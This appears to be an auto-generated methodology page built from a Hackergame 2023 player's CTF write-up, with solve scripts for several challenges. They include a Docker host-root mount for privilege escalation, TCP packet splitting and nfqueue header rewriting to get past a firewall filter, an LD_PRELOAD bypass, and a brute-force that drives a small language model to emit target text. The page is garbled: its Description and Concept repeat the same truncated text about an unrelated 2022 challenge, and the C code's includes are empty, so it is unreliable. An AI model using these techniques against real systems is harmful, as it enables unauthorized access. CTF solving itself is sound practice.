# 前言

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8603633B5DC9A364`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/hzqmwne/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/hzqmwne/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E7%81%AB%E7%9C%BC%E9%87%91%E7%9D%9B%E7%9A%84%E5%B0%8F%20E/README.md 需要在同一份源码编译出的不同二进制文件中找出匹配的函数。此题level3（要求200组O0与O3的匹配不低于30%正确率）只有两解（如果没记错的话），我是其中之一（另一位是mcfx，无悬念）。 出题人的预期解对前两关的预设是BinDiff（或者类似的Diaphora），而第三关是SAFE或jTrans等基于机器学习的方案。而mcfx的解法提到，Diaphora和Bindiff正确率在只有15%-22%，而手做正确率能高达70%！ 二进制匹配问题实际有两类截然不同的应用场景。一类用于比较细微差异，常用于bugfix分析等场景；另一类用于语义匹配，常用于库函数识别等场景。前者需要对代码差异非常敏感，后者需要从高度变异的两段代码中找出共性，这是天然矛盾的两个目标。 题目要求解决的显然是第二类场景，而很遗憾BinDiff和Diaphora主要针对第一类场景，这也解释了为什么它们在level3的表现极其糟糕。 但是为什么手做正确率能那么高呢？ 想一想人是怎么手做level1的：开两个IDA，左右分屏，固定左边的函数，滚动右边的函数，如果两边看起来很像，就选定它了！至少，正常人应该不会盯着汇编看。 O0与O3的二进制函数差异再大，终究是从同一份源代码编译而来的。 从抽象的角度看，编译器只是做了一份

## Concept

https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E7%81%AB%E7%9C%BC%E9%87%91%E7%9D%9B%E7%9A%84%E5%B0%8F%20E/README.md 需要在同一份源码编译出的不同二进制文件中找出匹配的函数。此题level3（要求200组O0与O3的匹配不低于30%正确率）只有两解（如果没记错的话），我是其中之一（另一位是mcfx，无悬念）。 出题人的预期解对前两关的预设是BinDiff（或者类似的Diaphora），而第三关是SAFE或jTrans等基于机器学习的方案。而mcfx的解法提到，Diaphora和Bindiff正确率在只有15%-22%，而手做正确率能高达70%！ 二进制匹配问题实际有两类截然不同的应用场景。一类用于比较细微差异，常用于bugfix分析等场景；另一类用于语义匹配，常用于库函数识别等场景。前者需要对代码差异非常敏感，后者需要从高度变异的两段代码中找出共性，这是天然矛盾的两个目标。 题目要求解决的显然是第二类场景，而很遗憾BinDiff和Diaphora主要针对第一类场景，这也解释了为什么它们在level3的表现极其糟糕。 但是为什么手做正确率能那么高呢？ 想一想人是怎么手做level1的：开两个IDA，左右分屏，固定左边的函数，滚动右边的函数，如果两边看起来很像，就选定它了！至少，正常人应该不会盯着汇编看。 O0与O3的二进制函数差异再大，终究是从同一份源代码编译而来的。 从抽象的角度看，编译器只是做了一份

## Objective

Reproduce the documented solution for 前言 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- HTTP 集邮册
- Docker for Everyone
- Docker for Everyone (command 2)

## Tools

curl, python, pwntools, openssl, git, docker, pycryptodome, sage

## Phases

### analysis: 组委会模拟器

忽略前端的花里胡哨，F12看请求，所有消息是一次性获得的，里面包含了时间。本地循环按时发送deleteMessage请求即可。

```python
import json
import re
import time
import requests

headers = {"Cookie": "session=<>"}

r = requests.get("http://{target_ip}:10021/api/checkToken", headers=headers)
#print(r.text)

r = requests.post("http://{target_ip}:10021/api/getMessages", headers=headers)
start_time = time.time()
#print(r.text)
messages = json.loads(r.text)["messages"]

for i, message in enumerate(messages):
    print(i, message)
    delay = message["delay"]
    text = message["text"]
    current_time = time.time()
    while current_time - start_time < delay:
        time.sleep(0.5)
        current_time = time.time()
    if re.search(r"hack\[[a-z]+\]", text):
        r = requests.post("http://{target_ip}:10021/api/deleteMessage", json={"id": i}, headers=headers)
        print(r.text)

r = requests.post("http://{target_ip}:10021/api/getflag", headers=headers)
print(r.text)
```

### analysis: HTTP 集邮册

无状态码：很早以前就知道http/0.9，所以这一问无压力。(GET /，不要跟版本号，则服务器会按照http/0.9处理，响应不包含头直接就是内容) 至于如何知道的，是因为懵懂时期曾尝试用curl访问nc的端口（唔）：（{target_ip}:10096是上面JSON ⊂ YAML?题目的地址） 12个状态码，对着MDN文档 https://developer.mozilla.org/en-US/docs/Web/HTTP/Status 逐个看：（官方交流群里对找第13个状态码很积极，不过相同的时间和精力我选择做后面的math题）

```bash
curl http://{target_ip}:10096
curl: (1) Received HTTP/0.9 when not allowed
```

**Expected:** 100：

GET / HTTP/1.1\r\n
Host: example.com\r\n
Expect: 100-continue\r\n
\r\n

 

200：

GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n

206：

GET / HTTP/1.1\r\n
Host: example.com\r\n
Range: bytes=0-1\r\n
\r\n

304：

GET / HTTP/1.1\r\n
Host: example.com\r\n
If-None-Match: "64dbafc8-267"\r\n
\r\n

400：

GET / HTTP/1.1\r\n
Hos: example.com\r\n\r\n

404：

GET /a HTTP/1.1\r\n
Host: example.com\r\n\r\n

405：

PUT /a HTTP/1.1\r\n
Host: example.com\r\n\r\n

412:

（这是前5个收集到的状态码之一）

HEAD /index.html HTTP/1.1\r\n
If-Match: 64dbafc8-267\r\n
Host: example.com\r\n\r\n

HTTP/1.1 412 Precondition Failed
Server: nginx/1.25.2
Date: Sat, 28 Oct 2023 10:35:28 GMT
Content-Type: text/html
Content-Length: 173
Connection: keep-alive

413：
（卡11个相当长时间，直到很久才收集到了它）
https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Expect

GET / HTTP/1.1\r\n
Host: example.com\r\n
Content-Length: 10000000000\r\n
\r\n

414：

GET /aaaa HTTP/1.1\r\n
Host: example.com\r\n
\r\n

416：

GET / HTTP/1.1

### analysis: Docker for Everyone

能够与非rootless的docker daemon交互等同于获得了root权限。 先把根目录映射进容器看看： 那就把主机的/dev/shm映射到docker内部：

```bash
docker run --rm -v /:/mnt -it alpine
```

### analysis: Docker for Everyone (command 2)

能够与非rootless的docker daemon交互等同于获得了root权限。 先把根目录映射进容器看看： 那就把主机的/dev/shm映射到docker内部：

```bash
docker run --rm -v /dev/shm:/mnt -it alpine
```

### analysis: 🪐 高频率星球

asciinema play asciinema_restore.rec > restore_dump.bin asciinema play 重放的同时dump到文件（现在看来其实用asciinema cat更好） vim打开，可以看到反复出现的翻页控制字符： 把这些控制字符批量替换为空，顺便把"\r\n"也还原成"\n"（"\r\n"是终端的换行） 最后手动删除文件头尾的其他控制字符，用nodejs运行即可

Documented artifact:
...
    "iMpdOxr4",
:^[[K^M^[[K ^[[KESC^H^H^HESC^[[K[^H[^[[K6^H6^[[K~^H~^M^[[K    "WONdOSodWPKv",
    "kSkjp8kZEq",
...
    "h19qnmkJ",
:^[[K^M^[[K ^[[KESC^H^H^HESC^[[K[^H[^[[K6^H6^[[K~^H~^M^[[K    "Ax95W6Pl",
    "WRytCMXh",
...

### analysis: 🪐 高频率星球 (command 2)

asciinema play asciinema_restore.rec > restore_dump.bin asciinema play 重放的同时dump到文件（现在看来其实用asciinema cat更好） vim打开，可以看到反复出现的翻页控制字符： 把这些控制字符批量替换为空，顺便把"\r\n"也还原成"\n"（"\r\n"是终端的换行） 最后手动删除文件头尾的其他控制字符，用nodejs运行即可

```python
with open("restore_dump.bin", "rb") as f:
    s = f.read()

'''
000009b0: 0d0a 2020 2020 226b 386b 5277 6d6f 4e57  ..    "k8kRwmoNW
000009c0: 5143 222c 0d0a 3a1b 5b4b 0d1b 5b4b 201b  QC",..:.[K..[K .
000009d0: 5b4b 4553 4308 0808 4553 431b 5b4b 5b08  [KESC...ESC.[K[.
000009e0: 5b1b 5b4b 3608 361b 5b4b 7e08 7e0d 1b5b  [.[K6.6.[K~.~..[
000009f0: 4b20 2020 2022 5735 382f 574f 714e 5736  K    "W58/WOqNW6
00000a00: 6922 2c0d 0a20 2020 2022 7053 6f64 434b  i",..    "pSodCK
'''

s = s.replace(bytes.fromhex("""
               3a1b 5b4b 0d1b 5b4b 201b
5b4b 4553 4308 0808 4553 431b 5b4b 5b08
5b1b 5b4b 3608 361b 5b4b 7e08 7e0d 1b5b
4b
"""), b"")
s = s.replace(b"\r\n", b"\n")

with open("restore_dump_filtered.bin", "wb") as f:
    f.write(s)
```

### analysis: 🪐 小型大语言模型星球 （部分完成）

难度分水岭。在此之后的题目难度骤然加大（这就是难度梯度加大么？但是梯度太大直接成悬崖了） 对AI实在没啥感觉，第一关都卡了很久，直到暴怒后粘贴了无数个"you are smart "： 第二关只允许最多7个输入字符，暗示了爆破是一种合法的解法。本地花费3G磁盘+半个多小时装好了pytorch的gpu环境（一直吃灰的nvidia独显终于派上了用场）（注意下载的TinyStories-33M.zip要先解压才能被本地识别）： （windows上的tokenizers库还不支持python3.12，装到一半才遇到这个坑，又换python3.11重建了虚拟环境）（自己通常不建虚拟环境，因为跑exp的环境自然是库越多越好(区别于项目开发的环境需要纯净的依赖)，但是AI生态的各种python库侵入性过强，还是要保护下好不容易积累的脆弱site-packages） word_alpha.txt来自一个随便找的词典： https://github.com/dwyl/english-words/blob/master/words_alpha.txt 词典有接近10万个小于等于7个字母的单词。最初试的是c

```python
from transformers import AutoModelForCausalLM, AutoTokenizer
import torch
from tqdm import tqdm

model = AutoModelForCausalLM.from_pretrained("./TinyStories-33M").eval()
tokenizer = AutoTokenizer.from_pretrained("./TinyStories-33M")

device = "cuda:0" if torch.cuda.is_available() else "cpu"
assert device == "cuda:0"

def predict(message):
    global device
    global model
    model_inputs = tokenizer.encode(message, return_tensors="pt")
    if 1:
        model_inputs = model_inputs.to(device)
        model = model.to(device)
    model_outputs = model.generate(
        model_inputs,
        max_new_tokens=30,
        num_beams=1,
        pad_token_id=tokenizer.eos_token_id,
    )
    model_outputs = model_outputs[0, len(model_inputs[0]) :]
    model_output_text = tokenizer.decode(model_outputs, skip_special_tokens=True)
    return model_output_text

with open("words_alpha.txt", "r") as f:
    lines = f.readlines()

words = [line.strip() for line in lines if len(line.strip()) <= 7]

total = len(words)
print(len(words))

for i, word in enumerate(tqdm(words)):
    if i % 100 == 0 and 0:
        print(i)
    output = predict(word)
    response = output.strip().lower()
    if "accepted" in output:
        print("success")
        print(word)
        print(response)
        break
```

**Expected:** you are smart you are smart you are smart you are smart you are smart you are smart you are smart you are smart you are smart you are smart you are smart you are smart

### analysis: 🪐 流式星球

题目直接把每个视频帧组成连续的图片流再转换为字节流，这期间丢失了宽度、高度、帧数三个重要信息。 第一反应是因式分解一下，但是给的字节流末尾随机切了一块，此方法不再成立。 那么不如暴力，猜测正常视频的宽度在100到1000之间，生成900张图片人工去看，很容易发现宽度为427的图片是正常的，所以宽度就是427；再从相邻两帧的图片识别出高度为759。 接下来绕了弯路想还原为视频再抽帧，后来反应过来为什么不直接输出图片呢：

```python
import cv2
import numpy as np

buffer = np.fromfile("video.bin", dtype=np.uint8)
print(len(buffer))    # 135146688 = 2**6 * 3 * 409 * 1721

'''
buffer = buffer.reshape((45048896, 3))
print(buffer)
for i in range(10):
    print(buffer[i])

for i in range(100, 1000):
    cv2.imwrite(f"tmpimgs/tmpimg{i}.png", buffer[:1000*i].reshape(1000,i,3))
'''

# 759*427
# 135146781 = 139 * 759*427 * 3

# cv2.imwrite(f"tmpimgs/tmpimg{i}.png", buffer[:1000*i].reshape(1000,i,3))

buffer = np.pad(buffer, (0, 135146781-135146688), 'constant')
buffer = buffer.reshape((139, 759, 427, 3))

for i in range(139):
    cv2.imwrite(f"tmpimgs/tmpimg{i}.png", buffer[i])

'''
# https://stackoverflow.com/questions/67253596/converting-numpy-array-to-videoframe
fps = 2
out = cv2.VideoWriter('video.mp4', cv2.VideoWriter_fourcc(*'mp4v'), fps, (427, 759))
for i in range(139):
    data = buffer[i, :, :, :]
    out.write(data)
'''
```

### flag_recovery: Komm, süsser Flagge （部分完成）

第一关只要让POST拆分到两个TCP包中即可绕过检查： 然后，第二关硬是卡了相当长时间（做题太规矩了，竟然没想到直接试试用第一关的exp打第二关……） 找到一篇文档 http://www.stearns.org/doc/archives/iptables-u32.v0.1.4.html 猜到了要利用reserved（p.s.这个词总是打成reversed）bit搞事情，但苦于不知道如何改包头。 第一轮试验，找各种用rawsocket实现的tcp协议栈，但大部分都跑不起来，不知道原因 第二轮试验，得知了python的scapy库能构造各种包并发送，但是无论怎么搞，发了syn包就会卡在sr1函数调用上，折腾不明白 后来，得知了nfqueue，可以实时劫持数据包，借此做出了第二题： 准备工作：网络环境有点复杂（至少两层路由器的nat+虚拟机的nat），保守起见直接连入给的openvpn，然后iptables配置数据包转发到nfqueue 第三关，大概看出来是要对每个数据包都加入"GET / HTTP"字符串，而且syn之类的握手包也不能例外。这里错误的理解了--from 0 --to 50以

```python
from pwn import *

token = "<>"

payload1 = f"""POST / HTTP/1.1\r\nHost: {target_ip}\r\nContent-Length: {len(token)}\r\n\r\n{token}"""

def solve1():
    s = remote("{target_ip}", 18080)
    s.send(payload1[:3])
    sleep(3)
    s.send(payload1[3:])
    s.interactive()

solve1()
```

### flag_recovery: Komm, süsser Flagge （部分完成） (command 2)

第一关只要让POST拆分到两个TCP包中即可绕过检查： 然后，第二关硬是卡了相当长时间（做题太规矩了，竟然没想到直接试试用第一关的exp打第二关……） 找到一篇文档 http://www.stearns.org/doc/archives/iptables-u32.v0.1.4.html 猜到了要利用reserved（p.s.这个词总是打成reversed）bit搞事情，但苦于不知道如何改包头。 第一轮试验，找各种用rawsocket实现的tcp协议栈，但大部分都跑不起来，不知道原因 第二轮试验，得知了python的scapy库能构造各种包并发送，但是无论怎么搞，发了syn包就会卡在sr1函数调用上，折腾不明白 后来，得知了nfqueue，可以实时劫持数据包，借此做出了第二题： 准备工作：网络环境有点复杂（至少两层路由器的nat+虚拟机的nat），保守起见直接连入给的openvpn，然后iptables配置数据包转发到nfqueue 第三关，大概看出来是要对每个数据包都加入"GET / HTTP"字符串，而且syn之类的握手包也不能例外。这里错误的理解了--from 0 --to 50以

```bash
sudo openvpn hg-guest.ovpn
sudo iptables -A OUTPUT -o hgovpn-guest -p tcp -j NFQUEUE --queue-num 1
```

### flag_recovery: Komm, süsser Flagge （部分完成） (command 3)

第一关只要让POST拆分到两个TCP包中即可绕过检查： 然后，第二关硬是卡了相当长时间（做题太规矩了，竟然没想到直接试试用第一关的exp打第二关……） 找到一篇文档 http://www.stearns.org/doc/archives/iptables-u32.v0.1.4.html 猜到了要利用reserved（p.s.这个词总是打成reversed）bit搞事情，但苦于不知道如何改包头。 第一轮试验，找各种用rawsocket实现的tcp协议栈，但大部分都跑不起来，不知道原因 第二轮试验，得知了python的scapy库能构造各种包并发送，但是无论怎么搞，发了syn包就会卡在sr1函数调用上，折腾不明白 后来，得知了nfqueue，可以实时劫持数据包，借此做出了第二题： 准备工作：网络环境有点复杂（至少两层路由器的nat+虚拟机的nat），保守起见直接连入给的openvpn，然后iptables配置数据包转发到nfqueue 第三关，大概看出来是要对每个数据包都加入"GET / HTTP"字符串，而且syn之类的握手包也不能例外。这里错误的理解了--from 0 --to 50以

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue as nfq

def packet_callback(packet):
    pkt = IP(packet.get_payload())
    print(pkt.show())

    pkt[IP].ttl = 64

    pkt[TCP].reserved = 15
    del pkt[IP].chksum
    del pkt[TCP].chksum

    print(pkt.show())

    packet.set_payload(bytes(pkt))
    packet.accept()

def main():
    q = nfq()
    q.bind(1, packet_callback)

    try:
        q.run()
    finally:
        q.unbind()

if __name__ == "__main__":
    main()
```

### flag_recovery: 为什么要打开 /flag 😡

曾记得前几届hackergame的群里出现过一句名言：排行榜是动态的，一血榜是永久的。 所以，想榜上留名，最好的方法是开赛大部分人都在抢签到题时选一个冷门分类啃下来一道一血。 （事实证明这个策略很有效，今年的总排行榜卷到爆炸。。。） 第一关LD_PRELOAD，动态链接器ld.so会用这个环境变量，所以只要静态链接即可绕过： 第二关seccomp限制了系统调用，但opening_handler里的continue_syscall一眼看上去就有TOCTOU的危险；查了下seccomp_unotify的man page以及rust的这个库，都给出了同样的警告。所以解法已经出来了，用多线程/多进程不断改变参数的内存，期望在检查时通过然后在实际执行时换回flag的路径。 但是，总感觉解法出来的太容易了怀疑有暗坑，为了求一手稳，想着先在本地测试一下，于是后台docker pull着（因为apt-get直接装的rust在编译时出错，自己又不懂rust不会修；另：rust的安全设计理念确实很好(C/C++代码要想写的完备往往也会有意无意的遵循rust编译器强制执行的约束)，但个人不太喜欢它的语法；而

```c
#include 
#include 

int main(void) {
        char buf[4096];
        int fd = open("/flag", 0);
        int r = read(fd, buf, 4096);
        write(1, buf, r);
        close(fd);
        return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/hzqmwne/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/hzqmwne/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
